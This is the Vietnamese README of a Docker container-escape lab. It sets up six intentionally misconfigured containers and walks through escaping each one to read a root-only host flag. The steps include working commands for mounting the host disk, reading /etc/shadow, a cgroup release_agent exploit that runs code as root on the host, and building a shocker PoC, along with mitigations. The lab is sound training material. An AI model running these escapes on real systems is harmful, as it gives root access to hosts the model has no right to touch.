# Docker Escape Lab

Môi trường Docker Compose gồm sáu container cấu hình hở có chủ đích, phục vụ nghiên cứu cơ chế cô lập của Linux kernel và thực hành các kỹ thuật thoát container trên máy cá nhân.

<p align="center">
  <img src="https://img.shields.io/badge/Docker-20.10%2B-2496ED?style=for-the-badge&logo=docker&logoColor=white" alt="Docker" />
  <img src="https://img.shields.io/badge/Linux-Kernel_5.x%2B-FCC624?style=for-the-badge&logo=linux&logoColor=black" alt="Linux" />
  <img src="https://img.shields.io/badge/Security-Container_Escape-E95420?style=for-the-badge" alt="Security" />
  <img src="https://img.shields.io/badge/Containers-6-7C3AED?style=for-the-badge" alt="Containers" />
  <img src="https://img.shields.io/badge/License-MIT-success?style=for-the-badge" alt="License MIT" />
</p>

<p align="center"><a href="README.md">English</a> · <strong>Tiếng Việt</strong></p>

> Toàn bộ cấu hình trong repository này cố ý thiết lập thiếu chặt chẽ nhằm phục vụ học tập và kiểm chứng bảo mật trên môi trường cô lập. Không áp dụng những kỹ thuật này lên hệ thống không thuộc quyền sở hữu hoặc chưa được cấp phép.

## Tổng quan

Mỗi service trong `docker-compose.yml` tái hiện một lỗi cấu hình thường gặp trong thực tế vận hành. Bên trong mỗi container có một file đánh dấu (`/flag1.txt` đến `/flag6.txt`) để xác định đúng mục tiêu, nhưng đọc được file này chưa chứng minh điều gì vì nó nằm ngay trong container. Mục tiêu thực sự là host flag tại `/host_flag.txt`, đặt quyền `600` nên chỉ root trên host mới đọc được. Lấy được file này từ bên trong container mới xác nhận đã thoát ra host với quyền root.

| # | Service | Lỗi cấu hình | Cơ chế thoát ra host |
|---|---|---|---|
| 1 | `lab-sock-escape` | `-v /var/run/docker.sock:...` | Khởi tạo container mới mount `/` của host rồi `chroot` |
| 2 | `lab-privileged-escape` | `privileged: true` | Mount trực tiếp phân vùng ổ đĩa của host |
| 3 | `lab-pid-escape` | `pid: host` + `SYS_PTRACE` | Truy cập rootfs của host thông qua `/proc/1/root` |
| 4 | `lab-volume-escape` | `-v /:/host:rw` | Ghi đè lịch cron hoặc chèn SSH key trên host |
| 5 | `lab-cap-sysadmin-escape` | `cap_add: SYS_ADMIN` (không cần `privileged`) | Lợi dụng `release_agent` của cgroup v1 |
| 6 | `lab-dac-escape` | `cap_add: DAC_READ_SEARCH` | Đọc file host qua `open_by_handle_at` (shocker) |

## Lưu ý môi trường

Lab hướng tới một host Linux chạy trực tiếp. Trên Windows WSL2, "host" mà mọi vector chạm tới là máy ảo Linux của WSL2, không phải Windows, và Vector 2 không áp dụng được vì WSL2 không expose ổ đĩa host kiểu `/dev/sda`. Vector 5 phụ thuộc vào việc host dùng cgroup v1; kiểm tra bằng `stat -fc %T /sys/fs/cgroup` (kết quả `cgroup2fs` nghĩa là cgroup v2, nơi đường `release_agent` đã bị chặn). Vector 2 đọc thẳng ổ đĩa host nên tên device thay đổi giữa SATA/SCSI (`/dev/sda`) và NVMe (`/dev/nvme0n1`); xác nhận bằng `lsblk` trước khi mount. Vector 6 giả định container dùng chung filesystem `ext4` của host và `/var/lib/docker` nằm cùng filesystem với host flag.

## Môi trường thực hành

Yêu cầu: đã cài đặt Docker và Docker Compose v2 trở lên trên một host Linux.

```bash
git clone https://github.com/Khanh1916/docker-escape-lab.git
cd docker-escape-lab
sh scripts/setup.sh
```

`setup.sh` ghi host flag chỉ-root-đọc-được vào `/host_flag.txt` (đổi đường dẫn qua biến `HOST_FLAG_PATH`) và khởi động cả sáu container. Nếu chỉ muốn chạy container mà không đặt host flag:

```bash
docker compose up -d
```

Xác nhận cả sáu cấu hình hở đều đang hoạt động:

```bash
sh scripts/verify_all.sh
```

## Các bước kiểm chứng

Mỗi vector kết thúc bằng việc đọc `/host_flag.txt`, file mà một container chưa thoát ra không thể đọc được.

### 1. Docker daemon socket

```bash
docker exec -it lab-sock-escape bash
docker run --rm -v /:/host alpine cat /host/host_flag.txt
```

Hoặc gọi trực tiếp daemon qua Unix socket khi container không cài CLI:

```bash
curl -s --unix-socket /var/run/docker.sock http://localhost/version
```

### 2. Container chạy chế độ privileged

```bash
docker exec -it lab-privileged-escape bash
lsblk
# Thay device bên dưới bằng phân vùng root của host mà lsblk hiển thị
mkdir -p /mnt/host_disk
mount /dev/sda1 /mnt/host_disk      # hoặc /dev/nvme0n1p1 trên host NVMe
cat /mnt/host_disk/host_flag.txt
head -n 5 /mnt/host_disk/etc/shadow
```

### 3. Dùng chung PID namespace với host

```bash
docker exec -it lab-pid-escape bash
ps aux | head -n 10
ls -la /proc/1/root/
cat /proc/1/root/host_flag.txt
```

### 4. Mount thư mục nhạy cảm của host

```bash
docker exec -it lab-volume-escape sh
ls -la /host
cat /host/host_flag.txt
echo "Escaped via volume mount" > /host/tmp/proof_escape.txt
```

### 5. CAP_SYS_ADMIN qua cgroup release_agent

Container này không mang cờ `privileged` và chỉ thêm một capability. Trên host dùng cgroup v1, `CAP_SYS_ADMIN` đủ để đăng ký một `release_agent` mà kernel sẽ chạy với quyền root trên host khi một cgroup trở nên rỗng.

```bash
docker exec -it lab-cap-sysadmin-escape bash

# Xác nhận host dùng cgroup v1 (trả về "tmpfs"). "cgroup2fs" nghĩa là đường này đã bị chặn.
stat -fc %T /sys/fs/cgroup

mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release

# Lấy đường dẫn rootfs của container trên host từ upperdir của overlay
host_path=$(sed -n 's/.*\bupperdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/exploit" > /tmp/cgrp/release_agent

cat > /exploit <<EOF
#!/bin/sh
cat /host_flag.txt > $host_path/flag_output
EOF
chmod +x /exploit

# Làm rỗng cgroup sẽ kích hoạt release_agent trên host
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /flag_output
```

### 6. CAP_DAC_READ_SEARCH (kỹ thuật "shocker")

Container này giữ nguyên capability mặc định và thêm `CAP_DAC_READ_SEARCH`. Capability này mở khóa `open_by_handle_at()`, hàm mở file theo handle của filesystem. Handle được phân giải dựa trên filesystem gốc của host thay vì theo mount view của container, nên với capability này một tiến trình có thể chạm tới file trên host vốn không hề được mount vào container, đồng thời bỏ qua luôn kiểm tra quyền đọc của file.

PoC là file `shocker.c` (bản đã chỉnh cho lab) nằm sẵn trong thư mục [`exploits/`](exploits/). Nó bám vào một bind mount xuất phát từ host (`/etc/hostname`) để lấy handle trên filesystem của host, rồi duyệt filesystem đó để chạm tới `/host_flag.txt` — target được hardcode sẵn trong PoC. Copy file vào container, biên dịch (`build-base` đã được cài sẵn), rồi chạy:

```bash
docker cp exploits/shocker.c lab-dac-escape:/shocker.c
docker exec -it lab-dac-escape sh
cc -Wall -std=c99 -O2 -static -o /tmp/shocker /shocker.c
/tmp/shocker      # không nhận tham số; nhấn Enter khi được hỏi
```

Xem thêm chi tiết trong [`exploits/README.md`](exploits/README.md).

## Thử thách nâng cao

Các vector phía trên chạy ổn định trên mọi host phù hợp. Các kỹ thuật sau để ở dạng tham khảo thay vì dựng thành service chạy sẵn, vì mỗi kỹ thuật phụ thuộc vào một kernel cụ thể, một phiên bản runc, hoặc một module biên dịch khớp với host, những thứ không thể tái hiện đồng nhất bên trong Compose:

- `CAP_SYS_MODULE`: nạp một kernel module tự dựng để thực thi code ở ring 0. Cần kernel header khớp với kernel đang chạy trên host.
- runc `CVE-2019-5736`: ghi đè binary `runc` của host từ bên trong container khi `docker exec`. Cần runc dính lỗi (< 1.0-rc6).
- "Leaky Vessels" `CVE-2024-21626`: một file descriptor bị rò cho phép bước build hoặc run thoát khỏi mount namespace. Cần runc dính lỗi (< 1.1.12).

## Biện pháp khắc phục

Không mount `/var/run/docker.sock` vào container ứng dụng hay CI runner. Với nhu cầu build image có thể chuyển sang Kaniko hoặc Buildah, còn nếu chỉ đọc thông tin container thì đặt `tecnativa/docker-socket-proxy` phía trước để giới hạn ở các endpoint `GET` chỉ đọc. Chặn cờ `privileged: true`, gỡ toàn bộ capability mặc định bằng `--cap-drop=ALL`, và tuyệt đối không thêm `SYS_ADMIN`, `SYS_MODULE` hay `DAC_READ_SEARCH` cho container không đáng tin. Gắn `:ro` cho mọi volume không cần ghi. Ngoài ra nên kích hoạt `userns-remap` trong `/etc/docker/daemon.json` (hoặc dùng Rootless Docker / Podman) kết hợp `--read-only --tmpfs /tmp`, và giữ host ở cgroup v2 để đường `release_agent` luôn bị chặn.

## Dọn dẹp

```bash
docker compose down
sudo rm -f /host_flag.txt
```

## Bài viết chi tiết & Giấy phép

Phân tích cơ chế kỹ thuật đầy đủ xem tại: [khanh1916.github.io/notes](https://khanh1916.github.io/notes)

Dự án phát hành theo [Giấy phép MIT](LICENSE).
